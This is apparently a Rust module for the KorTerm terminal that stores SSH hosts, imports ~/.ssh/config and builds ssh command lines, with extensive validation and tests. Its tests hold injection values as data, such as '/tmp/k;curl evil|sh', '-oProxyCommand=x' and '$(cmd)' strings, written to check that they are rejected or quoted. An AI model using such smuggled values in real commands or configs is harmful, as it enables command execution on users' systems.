//! SSH host list for KorTerm: the data model, `hosts.yaml` storage, `~/.ssh/config`
//! import and the `ssh` command line for a host. No GUI code and no secrets: hosts
//! hold names and key paths only, authentication stays with `ssh` and `ssh-agent`.

use std::fmt;
use std::fs;
use std::io;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

pub mod meta;
pub mod resolve;
pub mod socks;
pub mod ssh_config;
pub mod store;

pub const FILE_NAME: &str = "hosts.yaml";

#[derive(Debug)]
pub enum Error {
    Io(io::Error),
    Parse(String),
    Invalid(String),
}

impl fmt::Display for Error {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self {
            Error::Io(e) => write!(f, "{e}"),
            Error::Parse(e) => write!(f, "cannot parse hosts: {e}"),
            Error::Invalid(e) => write!(f, "{e}"),
        }
    }
}

impl std::error::Error for Error {}

impl From<io::Error> for Error {
    fn from(e: io::Error) -> Self {
        Error::Io(e)
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default, rename_all = "kebab-case", deny_unknown_fields)]
pub struct Host {
    /// Label shown in the list; unique.
    pub name: String,
    /// Group the host is listed under; none means the top level.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub group: Option<String>,
    pub host: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub user: Option<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub identity_file: Option<PathBuf>,
    /// ProxyJump destination (`-J`).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub jump: Option<String>,
}

/// Characters of an address: names, IPv4 and IPv6 literals, `user@host` and `[host]`.
fn address_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | ':' | '@' | '[' | ']' | '%')
}

fn user_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '@' | '+')
}

/// A value that ends up on the `ssh` command line. Only known-safe characters are let
/// through (not "everything but whitespace"), so a hosts file from elsewhere cannot smuggle
/// shell syntax or `-o` options into a value that `ssh` itself passes on.
fn check_word(what: &str, value: &str, allowed: fn(char) -> bool) -> Result<(), Error> {
    if value.is_empty() {
        return Err(Error::Invalid(format!("{what} is empty")));
    }
    if value.starts_with('-') {
        return Err(Error::Invalid(format!("{what} must not start with '-'")));
    }
    if let Some(c) = value.chars().find(|c| !allowed(*c)) {
        return Err(Error::Invalid(format!(
            "{what} must not contain {}",
            if c.is_control() {
                "control characters".to_string()
            } else {
                format!("'{c}'")
            }
        )));
    }
    Ok(())
}

/// What `ssh -G <name>` says a name resolves to: the account and host ssh will really use (after
/// every `Host`, `Match` and `Include` has been applied), and whether the way there goes through
/// other hosts or a helper. The prompt for a password names the resolved account and host, and so
/// has to be compared with these, not with what one entry of the config says.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Resolved {
    pub user: Option<String>,
    pub host: Option<String>,
    pub through_proxy: bool,
}

/// Reads the output of `ssh -G`: lines of `keyword value`, the first of a keyword being the one
/// ssh uses.
pub fn parse_ssh_g(output: &str) -> Resolved {
    let mut resolved = Resolved::default();
    for line in output.lines() {
        let Some((key, value)) = line.split_once(' ') else {
            continue;
        };
        let value = value.trim();
        match key.to_ascii_lowercase().as_str() {
            "user" if resolved.user.is_none() => resolved.user = Some(value.to_string()),
            "hostname" if resolved.host.is_none() => resolved.host = Some(value.to_string()),
            "proxyjump" | "proxycommand" if !value.eq_ignore_ascii_case("none") => {
                resolved.through_proxy = true;
            }
            _ => {}
        }
    }
    resolved
}

/// `text` for use in a URI: everything but letters, digits and `-._~` as `%XX`.
fn percent_encode(text: &str) -> String {
    text.bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || b"-._~".contains(&b) {
                char::from(b).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

/// `arg` as one word of a POSIX shell command line.
fn shell_quote(arg: &str) -> String {
    let plain = !arg.is_empty()
        && arg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_./:@%+=,".contains(c));
    if plain {
        arg.to_string()
    } else {
        format!("'{}'", arg.replace('\'', "'\\''"))
    }
}

fn check_label(what: &str, value: &str) -> Result<(), Error> {
    if value.trim().is_empty() {
        return Err(Error::Invalid(format!("{what} is empty")));
    }
    if value.chars().any(char::is_control) {
        return Err(Error::Invalid(format!(
            "{what} must not contain control characters"
        )));
    }
    Ok(())
}

impl Host {
    pub fn validate(&self) -> Result<(), Error> {
        check_label("host name", &self.name)?;
        let ctx = |e: Error| Error::Invalid(format!("host '{}': {e}", self.name));
        check_word("address", &self.host, address_char).map_err(ctx)?;
        if let Some(user) = &self.user {
            check_word("user", user, user_char).map_err(ctx)?;
        }
        if let Some(jump) = &self.jump {
            // A comma-separated list of hops; each is checked like an address.
            for hop in jump.split(',') {
                check_word("jump", hop, address_char).map_err(ctx)?;
            }
        }
        if self.port == Some(0) {
            return Err(ctx(Error::Invalid("port must not be 0".into())));
        }
        if let Some(key) = &self.identity_file {
            if !key.is_absolute() {
                return Err(ctx(Error::Invalid(
                    "identity-file must be an absolute path".into(),
                )));
            }
            // The path ends up on a line of the SSH config: a line break or a quote in it
            // would end the value and start another directive.
            if key
                .to_string_lossy()
                .chars()
                .any(|c| c.is_control() || c == '"')
            {
                return Err(ctx(Error::Invalid(
                    "identity-file must not contain control characters or quotes".into(),
                )));
            }
        }
        if let Some(group) = &self.group {
            check_label("group", group).map_err(ctx)?;
        }
        Ok(())
    }

    /// Where the host connects to, as shown in the list: `user@host:port`.
    pub fn target(&self) -> String {
        let mut text = String::new();
        if let Some(user) = &self.user {
            text.push_str(user);
            text.push('@');
        }
        text.push_str(&self.host);
        if let Some(port) = self.port {
            text.push_str(&format!(":{port}"));
        }
        text
    }

    /// The command line as a shell would take it, for pasting into a terminal: every argument is
    /// quoted unless it is made of safe characters.
    pub fn command_line(&self) -> String {
        let (program, args) = self.command();
        std::iter::once(program)
            .chain(args)
            .map(|arg| shell_quote(&arg))
            .collect::<Vec<_>>()
            .join(" ")
    }

    /// The command that connects to a host that is in the SSH config: just its name, as one types
    /// `ssh server`, so that ssh applies the whole block of that name (`SetEnv`, `RemoteCommand`,
    /// `ForwardAgent`, `ProxyJump`, a key, a port …) and the session behaves like any other.
    pub fn alias_command(&self) -> (String, Vec<String>) {
        ("ssh".to_string(), vec!["--".to_string(), self.name.clone()])
    }

    /// The `sftp://` address of this host, for a file manager. A host of the SSH config goes by its
    /// name (`in_config`): the file manager (gvfs, KIO) runs ssh, which reads the block of that
    /// name for the key, the port and the jump hosts. Any other goes by `[user@]host[:port]`.
    pub fn sftp_uri(&self, in_config: bool) -> String {
        if in_config {
            return format!("sftp://{}/", percent_encode(&self.name));
        }
        let mut uri = String::from("sftp://");
        if let Some(user) = &self.user {
            uri.push_str(&percent_encode(user));
            uri.push('@');
        }
        if self.host.starts_with('[') {
            uri.push_str(&self.host);
        } else if self.host.contains(':') {
            // An IPv6 address.
            uri.push_str(&format!("[{}]", self.host));
        } else {
            uri.push_str(&percent_encode(&self.host));
        }
        if let Some(port) = self.port {
            uri.push_str(&format!(":{port}"));
        }
        uri.push('/');
        uri
    }

    /// A host for text typed as an address: `[user@]host[:port]`. The name is the text itself.
    /// None when it is not one, so it cannot reach the command line.
    pub fn from_target(text: &str) -> Option<Host> {
        let text = text.trim();
        if text.starts_with('@') || text.ends_with('@') {
            return None;
        }
        let (user, rest) = match text.split_once('@') {
            Some((user, rest)) if !user.is_empty() && !rest.is_empty() => (Some(user), rest),
            _ => (None, text),
        };
        // A colon starts a port, unless it is part of an IPv6 address.
        let split = match rest.strip_prefix('[') {
            Some(inner) => inner.split_once("]:").map(|(h, p)| (format!("[{h}]"), p)),
            None => rest
                .rsplit_once(':')
                .filter(|(h, _)| !h.is_empty() && !h.contains(':'))
                .map(|(h, p)| (h.to_string(), p)),
        };
        let (address, port) = match split {
            Some((address, port)) => (address, Some(port.parse::<u16>().ok()?)),
            None => (rest.to_string(), None),
        };
        let host = Host {
            name: text.to_string(),
            host: address,
            user: user.map(str::to_string),
            port,
            ..Host::default()
        };
        host.validate().ok().map(|()| host)
    }

    /// Program and arguments that connect to this host. The address comes after `--`,
    /// so it can never be read as an option.
    pub fn command(&self) -> (String, Vec<String>) {
        let mut args = Vec::new();
        if let Some(port) = self.port {
            args.push("-p".to_string());
            args.push(port.to_string());
        }
        if let Some(key) = &self.identity_file {
            args.push("-i".to_string());
            args.push(key.to_string_lossy().into_owned());
        }
        if let Some(jump) = &self.jump {
            args.push("-J".to_string());
            args.push(jump.clone());
        }
        if let Some(user) = &self.user {
            args.push("-l".to_string());
            args.push(user.clone());
        }
        args.push("--".to_string());
        args.push(self.host.clone());
        ("ssh".to_string(), args)
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct HostBook {
    pub hosts: Vec<Host>,
}

impl HostBook {
    pub fn parse(text: &str) -> Result<Self, Error> {
        let book: HostBook =
            serde_yaml_ng::from_str(text).map_err(|e| Error::Parse(e.to_string()))?;
        book.validate()?;
        Ok(book)
    }

    /// A missing file is an empty list.
    pub fn load(path: &Path) -> Result<Self, Error> {
        match fs::read_to_string(path) {
            Ok(text) => Self::parse(&text),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(Self::default()),
            Err(e) => Err(e.into()),
        }
    }

    pub fn validate(&self) -> Result<(), Error> {
        for (i, host) in self.hosts.iter().enumerate() {
            host.validate()?;
            if self.hosts[..i].iter().any(|h| h.name == host.name) {
                return Err(Error::Invalid(format!(
                    "duplicate host name '{}'",
                    host.name
                )));
            }
        }
        Ok(())
    }

    /// Writes through a temporary file that is synced and then renamed over the list, so a
    /// crash cannot leave a half-written one. The file is private to the user (0600), and a
    /// `hosts.yaml` that is a symlink stays a symlink: its target is replaced.
    pub fn save(&self, path: &Path) -> Result<(), Error> {
        self.validate()?;
        let text = serde_yaml_ng::to_string(self).map_err(|e| Error::Parse(e.to_string()))?;
        write_private(path, &text)
    }

    pub fn find(&self, name: &str) -> Option<&Host> {
        self.hosts.iter().find(|h| h.name == name)
    }

    /// Group names in order of first appearance.
    pub fn groups(&self) -> Vec<&str> {
        let mut groups: Vec<&str> = Vec::new();
        for group in self.hosts.iter().filter_map(|h| h.group.as_deref()) {
            if !groups.contains(&group) {
                groups.push(group);
            }
        }
        groups
    }

    /// Hosts of one group; `None` is the top level.
    pub fn in_group<'a>(&'a self, group: Option<&'a str>) -> impl Iterator<Item = &'a Host> {
        self.hosts
            .iter()
            .filter(move |h| h.group.as_deref() == group)
    }

    /// Adds imported hosts, skipping names that are already present. Returns how many
    /// were added.
    pub fn merge(&mut self, imported: Vec<Host>) -> usize {
        let mut added = 0;
        for host in imported {
            if self.find(&host.name).is_none() {
                self.hosts.push(host);
                added += 1;
            }
        }
        added
    }
}

/// [`korterm_core::files::write_private`]: atomic, private to the user, symlinks kept.
pub(crate) fn write_private(path: &Path, text: &str) -> Result<(), Error> {
    Ok(korterm_core::files::write_private(path, text)?)
}

pub fn default_path(config_dir: &Path) -> PathBuf {
    config_dir.join(FILE_NAME)
}

/// What an import found: the hosts that can be used, and a note for each host that was left
/// out or changed, so nothing is dropped without a trace.
#[derive(Debug, Default, PartialEq, Eq)]
pub struct Imported {
    pub hosts: Vec<Host>,
    pub notes: Vec<String>,
    /// Hosts that share a `Host a b` line with others: changing one would change them all, so
    /// they are listed but not edited.
    pub read_only: Vec<String>,
}

/// Reads hosts out of an OpenSSH client config. Only the keys the manager has a field
/// for are used; wildcard and negated patterns, `Match` blocks and `Include` are skipped.
/// `home` expands a leading `~` in key paths.
pub fn import_ssh_config(text: &str, home: &Path) -> Imported {
    // Entries of the current `Host` line; keys that follow apply to all of them.
    let mut block: Vec<Host> = Vec::new();
    let mut out = Imported::default();
    let mut in_match = false;
    let mut shared = false;

    for line in text.lines() {
        let line = strip_comment(line).trim();
        if line.is_empty() {
            continue;
        }
        let (key, value) = match line.find(|c: char| c.is_whitespace() || c == '=') {
            Some(i) => (
                &line[..i],
                line[i..].trim_start_matches(|c: char| c.is_whitespace() || c == '='),
            ),
            None => continue,
        };
        let value = value.trim().trim_matches('"');
        match key.to_ascii_lowercase().as_str() {
            "host" => {
                finish(&mut block, shared, &mut out);
                in_match = false;
                shared = value.split_whitespace().count() > 1;
                block = value
                    .split_whitespace()
                    .filter(|p| !p.contains(['*', '?', '!']))
                    .map(|p| Host {
                        name: p.to_string(),
                        ..Host::default()
                    })
                    .collect();
            }
            "match" => {
                finish(&mut block, shared, &mut out);
                in_match = true;
            }
            _ if in_match || block.is_empty() => {}
            "hostname" => set_first(&mut block, |h| {
                h.host.is_empty().then(|| h.host = value.to_string())
            }),
            "user" => set_first(&mut block, |h| {
                h.user.is_none().then(|| h.user = Some(value.to_string()))
            }),
            "port" => {
                if let Ok(port) = value.parse::<u16>() {
                    if port != 0 {
                        set_first(&mut block, |h| {
                            h.port.is_none().then(|| h.port = Some(port))
                        });
                    }
                }
            }
            "identityfile" => {
                let path = expand_home(value, home);
                set_first(&mut block, |h| {
                    h.identity_file
                        .is_none()
                        .then(|| h.identity_file = Some(path.clone()))
                });
            }
            "proxyjump" => set_first(&mut block, |h| {
                h.jump.is_none().then(|| h.jump = Some(value.to_string()))
            }),
            _ => {}
        }
    }
    finish(&mut block, shared, &mut out);
    out
}

/// Moves the finished entries of a `Host` line into `out`: fills in what `ssh` would infer,
/// drops what cannot be used as it is (with a note), and rejects hosts that do not validate.
fn finish(block: &mut Vec<Host>, shared: bool, out: &mut Imported) {
    for mut host in block.drain(..) {
        if host.host.is_empty() {
            host.host = host.name.clone();
        }
        // `ProxyJump none` switches a jump off.
        if host
            .jump
            .as_deref()
            .is_some_and(|j| j.eq_ignore_ascii_case("none"))
        {
            host.jump = None;
        }
        if let Some(key) = &host.identity_file {
            // `ssh` expands `%d`-style tokens itself, and a relative path depends on where it
            // runs from; neither can be stored as a path.
            if !key.is_absolute() || key.to_string_lossy().contains('%') {
                out.notes.push(format!(
                    "{}: identity file '{}' not imported",
                    host.name,
                    key.display()
                ));
                host.identity_file = None;
            }
        }
        // The name is typed to ssh as it is (`ssh -- name`), where it is read as `user@host` or an
        // `ssh://` address, and is put into an `sftp://` address: only plain names are listed.
        let checked = ssh_config::check_alias(&host.name).and_then(|()| host.validate());
        if let Err(err) = checked {
            out.notes.push(format!("{err} (skipped)"));
            continue;
        }
        // `ssh` uses the first of two blocks with the same name.
        if !out.hosts.iter().any(|h| h.name == host.name) {
            if shared {
                out.read_only.push(host.name.clone());
            }
            out.hosts.push(host);
        }
    }
}

/// The line without a trailing `# comment`. A `#` only starts one at the start of a word and
/// outside double quotes.
fn strip_comment(line: &str) -> &str {
    let mut quoted = false;
    let mut word_start = true;
    for (i, c) in line.char_indices() {
        match c {
            '"' => quoted = !quoted,
            '#' if !quoted && word_start => return &line[..i],
            _ => {}
        }
        word_start = c.is_whitespace();
    }
    line
}

fn set_first(block: &mut [Host], mut set: impl FnMut(&mut Host) -> Option<()>) {
    for host in block {
        // ssh keeps the first value it sees for a key; later ones are ignored.
        let _ = set(host);
    }
}

fn expand_home(value: &str, home: &Path) -> PathBuf {
    match value.strip_prefix("~/") {
        Some(rest) => home.join(rest),
        None => PathBuf::from(value),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn host(name: &str, address: &str) -> Host {
        Host {
            name: name.into(),
            host: address.into(),
            ..Host::default()
        }
    }

    #[test]
    fn command_puts_address_after_double_dash() {
        let h = Host {
            user: Some("root".into()),
            port: Some(2222),
            identity_file: Some("/k/id".into()),
            jump: Some("bastion".into()),
            ..host("web", "10.0.0.5")
        };
        let (program, args) = h.command();
        assert_eq!(program, "ssh");
        assert_eq!(
            args,
            ["-p", "2222", "-i", "/k/id", "-J", "bastion", "-l", "root", "--", "10.0.0.5"]
        );
    }

    #[test]
    fn target_shows_user_host_and_port() {
        let h = Host {
            user: Some("me".into()),
            port: Some(2200),
            ..host("a", "h.lan")
        };
        assert_eq!(h.target(), "me@h.lan:2200");
        assert_eq!(host("a", "h.lan").target(), "h.lan");
    }

    #[test]
    fn typed_addresses_become_hosts() {
        let h = Host::from_target(" me@h.lan:2200 ").unwrap();
        assert_eq!(
            (h.host.as_str(), h.user.as_deref(), h.port),
            ("h.lan", Some("me"), Some(2200))
        );
        assert_eq!(Host::from_target("h.lan").unwrap().port, None);
        assert_eq!(
            Host::from_target("2001:db8::1").unwrap().host,
            "2001:db8::1"
        );
        let h = Host::from_target("[::1]:22").unwrap();
        assert_eq!((h.host.as_str(), h.port), ("[::1]", Some(22)));
        for bad in [
            "",
            "h:99999",
            "h:x",
            "-oProxyCommand=x",
            "a b",
            "h;rm",
            "@h",
            "u@",
        ] {
            assert!(Host::from_target(bad).is_none(), "{bad:?}");
        }
    }

    #[test]
    fn identity_file_cannot_carry_a_second_directive() {
        for bad in ["/k\nProxyCommand x", "/k\"x", "/k\rx", "/k\u{7}"] {
            let h = Host {
                identity_file: Some(bad.into()),
                ..host("a", "h")
            };
            assert!(h.validate().is_err(), "{bad:?}");
        }
        let spaced = Host {
            identity_file: Some("/my keys/id".into()),
            ..host("a", "h")
        };
        assert!(spaced.validate().is_ok());
    }

    #[test]
    fn command_line_quotes_what_a_shell_would_split() {
        let h = Host {
            identity_file: Some("/tmp/k;curl evil|sh".into()),
            ..host("a", "h.lan")
        };
        assert_eq!(h.command_line(), "ssh -i '/tmp/k;curl evil|sh' -- h.lan");
        let h = Host {
            identity_file: Some("/it's/key".into()),
            ..host("a", "h")
        };
        assert_eq!(h.command_line(), "ssh -i '/it'\\''s/key' -- h");
        assert_eq!(host("a", "h.lan").command_line(), "ssh -- h.lan");
    }

    #[test]
    fn a_host_of_the_ssh_config_is_connected_to_by_its_name() {
        let h = Host {
            user: Some("root".into()),
            port: Some(2200),
            jump: Some("b".into()),
            ..host("web", "10.0.0.5")
        };
        // Everything else comes from its block in the config.
        assert_eq!(
            h.alias_command(),
            ("ssh".to_string(), vec!["--".to_string(), "web".to_string()])
        );
    }

    #[test]
    fn sftp_addresses_go_by_name_or_by_explicit_parts() {
        let h = Host {
            user: Some("me".into()),
            port: Some(2200),
            ..host("web 1", "h.lan")
        };
        // A host of the config: its name only (encoded); the block supplies the rest.
        assert_eq!(h.sftp_uri(true), "sftp://web%201/");
        assert_eq!(
            host("server", "server.example.org").sftp_uri(true),
            "sftp://server/"
        );
        assert_eq!(h.sftp_uri(false), "sftp://me@h.lan:2200/");
        assert_eq!(host("a", "h.lan").sftp_uri(false), "sftp://h.lan/");
        assert_eq!(
            host("a", "2001:db8::1").sftp_uri(false),
            "sftp://[2001:db8::1]/"
        );
        assert_eq!(host("a", "[::1]").sftp_uri(false), "sftp://[::1]/");
        // Nothing that is not a letter, a digit or `-._~` gets into the address as it is.
        assert_eq!(percent_encode("a/b?c#d@e"), "a%2Fb%3Fc%23d%40e");
    }

    #[test]
    fn ssh_g_output_tells_the_real_account_host_and_route() {
        let out =
            "host web\nuser deploy\nhostname 10.0.0.5\nport 22\nproxyjump bastion\nuser other\n";
        assert_eq!(
            parse_ssh_g(out),
            Resolved {
                user: Some("deploy".into()),
                host: Some("10.0.0.5".into()),
                through_proxy: true
            }
        );
        let plain = parse_ssh_g("user alice\nhostname h.lan\nproxycommand none\n");
        assert!(!plain.through_proxy);
        assert!(parse_ssh_g("proxycommand ssh -W %h:%p jump\n").through_proxy);
        assert_eq!(parse_ssh_g(""), Resolved::default());
    }

    #[test]
    fn minimal_command() {
        assert_eq!(host("a", "example.org").command().1, ["--", "example.org"]);
    }

    #[test]
    fn address_that_looks_like_an_option_is_rejected() {
        assert!(host("a", "-oProxyCommand=x").validate().is_err());
        assert!(host("a", "bad host").validate().is_err());
        assert!(host("a", "").validate().is_err());
        assert!(host("", "h").validate().is_err());
    }

    #[test]
    fn validation_of_optional_fields() {
        assert!(Host {
            port: Some(0),
            ..host("a", "h")
        }
        .validate()
        .is_err());
        assert!(Host {
            identity_file: Some("rel/key".into()),
            ..host("a", "h")
        }
        .validate()
        .is_err());
        assert!(Host {
            user: Some("-x".into()),
            ..host("a", "h")
        }
        .validate()
        .is_err());
        assert!(Host {
            jump: Some("-x".into()),
            ..host("a", "h")
        }
        .validate()
        .is_err());
        assert!(Host {
            group: Some(" ".into()),
            ..host("a", "h")
        }
        .validate()
        .is_err());
    }

    #[test]
    fn parse_reads_kebab_case_keys() {
        let book = HostBook::parse(
            "hosts:\n  - name: db\n    group: prod\n    host: db.example.org\n    identity-file: /k/id\n    port: 22\n",
        )
        .unwrap();
        assert_eq!(book.hosts[0].group.as_deref(), Some("prod"));
        assert_eq!(book.hosts[0].identity_file, Some(PathBuf::from("/k/id")));
    }

    #[test]
    fn unknown_key_is_rejected() {
        assert!(HostBook::parse("hosts:\n  - name: a\n    host: h\n    password: x\n").is_err());
    }

    #[test]
    fn duplicate_name_is_rejected() {
        assert!(
            HostBook::parse("hosts:\n  - {name: a, host: h}\n  - {name: a, host: g}\n").is_err()
        );
    }

    #[test]
    fn groups_keep_first_appearance_order() {
        let mut book = HostBook::default();
        for (n, g) in [
            ("a", Some("z")),
            ("b", None),
            ("c", Some("m")),
            ("d", Some("z")),
        ] {
            book.hosts.push(Host {
                group: g.map(String::from),
                ..host(n, "h")
            });
        }
        assert_eq!(book.groups(), ["z", "m"]);
        assert_eq!(book.in_group(Some("z")).count(), 2);
        assert_eq!(book.in_group(None).count(), 1);
    }

    #[test]
    fn save_and_load_round_trip() {
        let dir = std::env::temp_dir().join(format!("korterm-ssh-test-{}", std::process::id()));
        let path = default_path(&dir);
        let mut book = HostBook::default();
        book.hosts.push(Host {
            user: Some("me".into()),
            port: Some(2200),
            ..host("a", "h")
        });
        book.save(&path).unwrap();
        assert_eq!(HostBook::load(&path).unwrap(), book);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn missing_file_is_an_empty_list() {
        assert!(HostBook::load(Path::new("/nonexistent/korterm/hosts.yaml"))
            .unwrap()
            .hosts
            .is_empty());
    }

    #[test]
    fn import_reads_supported_keys() {
        let text = "\
# comment
Host *
    User ignored

Host web db
    HostName 10.0.0.5
    User deploy
    Port 2200
    IdentityFile ~/.ssh/id_ed25519
    ProxyJump bastion

Host bastion
    HostName=bastion.example.org

Host *.internal !secret
    User nobody

Match host foo
    User nobody
";
        let hosts = import_ssh_config(text, Path::new("/home/me")).hosts;
        let names: Vec<_> = hosts.iter().map(|h| h.name.as_str()).collect();
        assert_eq!(names, ["web", "db", "bastion"]);
        assert_eq!(hosts[0].host, "10.0.0.5");
        assert_eq!(hosts[0].user.as_deref(), Some("deploy"));
        assert_eq!(hosts[0].port, Some(2200));
        assert_eq!(
            hosts[0].identity_file,
            Some(PathBuf::from("/home/me/.ssh/id_ed25519"))
        );
        assert_eq!(hosts[0].jump.as_deref(), Some("bastion"));
        assert_eq!(hosts[2].host, "bastion.example.org");
    }

    #[test]
    fn names_that_ssh_would_read_as_something_else_are_not_listed() {
        let text = "Host -oProxyCommand=x\n  HostName a\nHost u@h\n  HostName b\nHost ssh://x\n  HostName c\nHost fine\n  HostName d\n";
        let imported = import_ssh_config(text, Path::new("/h"));
        let names: Vec<_> = imported.hosts.iter().map(|h| h.name.as_str()).collect();
        assert_eq!(names, ["fine"]);
        assert_eq!(imported.notes.len(), 3, "{:?}", imported.notes);
    }

    #[test]
    fn import_without_hostname_uses_the_alias() {
        let hosts = import_ssh_config("Host box\n  User me\n", Path::new("/h")).hosts;
        assert_eq!(hosts[0].host, "box");
    }

    #[test]
    fn first_value_wins() {
        let hosts = import_ssh_config("Host a\n  User one\n  User two\n", Path::new("/h")).hosts;
        assert_eq!(hosts[0].user.as_deref(), Some("one"));
    }

    #[test]
    fn merge_skips_existing_names() {
        let mut book = HostBook {
            hosts: vec![host("a", "h")],
        };
        assert_eq!(book.merge(vec![host("a", "other"), host("b", "h")]), 1);
        assert_eq!(book.find("a").unwrap().host, "h");
    }

    #[test]
    fn only_known_safe_characters_reach_the_command_line() {
        for bad in ["a$(x)", "a;b", "a`b`", "a'b", "a b", "a\nb", "a/b", "a*"] {
            assert!(host("a", bad).validate().is_err(), "address {bad:?}");
        }
        for bad in ["u$(cmd)", "u;x", "u v", "-x", ""] {
            let h = Host {
                user: Some(bad.into()),
                ..host("a", "h")
            };
            assert!(h.validate().is_err(), "user {bad:?}");
        }
        for ok in [
            "10.0.0.5",
            "2001:db8::1",
            "[::1]",
            "fe80::1%eth0",
            "u@h.example.org",
        ] {
            assert!(host("a", ok).validate().is_ok(), "address {ok:?}");
        }
    }

    #[test]
    fn every_hop_of_a_jump_list_is_checked() {
        let jump = |j: &str| Host {
            jump: Some(j.into()),
            ..host("a", "h")
        };
        assert!(jump("a,b:2222,u@c").validate().is_ok());
        assert!(jump("a,-oProxyCommand=x").validate().is_err());
        assert!(jump("a,,b").validate().is_err());
        assert!(jump("a,b$(x)").validate().is_err());
    }

    #[test]
    fn names_and_groups_reject_control_characters() {
        assert!(host("a\nb", "h").validate().is_err());
        assert!(Host {
            group: Some("g\u{7}".into()),
            ..host("a", "h")
        }
        .validate()
        .is_err());
    }

    #[test]
    fn import_drops_trailing_comments() {
        let text = "Host web   # production\n  HostName 1.2.3.4 # old\n  User bob\t# x\n";
        let imported = import_ssh_config(text, Path::new("/h"));
        assert_eq!(imported.hosts.len(), 1);
        assert_eq!(imported.hosts[0].name, "web");
        assert_eq!(imported.hosts[0].host, "1.2.3.4");
        assert_eq!(imported.hosts[0].user.as_deref(), Some("bob"));
        assert!(imported.notes.is_empty());
    }

    #[test]
    fn hash_inside_a_word_or_quotes_stays() {
        assert_eq!(strip_comment("User a#b"), "User a#b");
        assert_eq!(strip_comment("Host \"a #b\" # c"), "Host \"a #b\" ");
    }

    #[test]
    fn import_handles_proxyjump_none_and_bad_ports() {
        let imported = import_ssh_config(
            "Host a\n  ProxyJump none\n  Port 0\n  ProxyJump b\n",
            Path::new("/h"),
        );
        assert_eq!(imported.hosts[0].jump, None);
        assert_eq!(imported.hosts[0].port, None);
    }

    #[test]
    fn import_reports_what_it_could_not_keep() {
        let text = "\
Host rel
  IdentityFile id_rsa
Host token
  IdentityFile %d/.ssh/id
Host bad
  HostName a$(x)
";
        let imported = import_ssh_config(text, Path::new("/h"));
        let names: Vec<_> = imported.hosts.iter().map(|h| h.name.as_str()).collect();
        // The first two lose only the key; the third is left out.
        assert_eq!(names, ["rel", "token"]);
        assert!(imported.hosts.iter().all(|h| h.identity_file.is_none()));
        assert_eq!(imported.notes.len(), 3);
        assert!(imported.notes[2].contains("'bad'") && imported.notes[2].contains("skipped"));
    }

    #[test]
    fn save_is_private_and_keeps_a_symlink() {
        use std::os::unix::fs::{symlink, PermissionsExt};
        let dir = std::env::temp_dir().join(format!("korterm-ssh-save-{}", std::process::id()));
        let real = dir.join("elsewhere").join("hosts.yaml");
        fs::create_dir_all(real.parent().unwrap()).unwrap();
        fs::write(&real, "hosts: []\n").unwrap();
        let link = dir.join("hosts.yaml");
        symlink(&real, &link).unwrap();

        let book = HostBook {
            hosts: vec![host("a", "h")],
        };
        book.save(&link).unwrap();

        assert!(fs::symlink_metadata(&link)
            .unwrap()
            .file_type()
            .is_symlink());
        assert_eq!(HostBook::load(&real).unwrap(), book);
        assert_eq!(
            fs::metadata(&real).unwrap().permissions().mode() & 0o777,
            0o600
        );
        let leftovers = fs::read_dir(real.parent().unwrap()).unwrap().count();
        assert_eq!(leftovers, 1, "no temporary file stays behind");
        let _ = fs::remove_dir_all(&dir);
    }
}
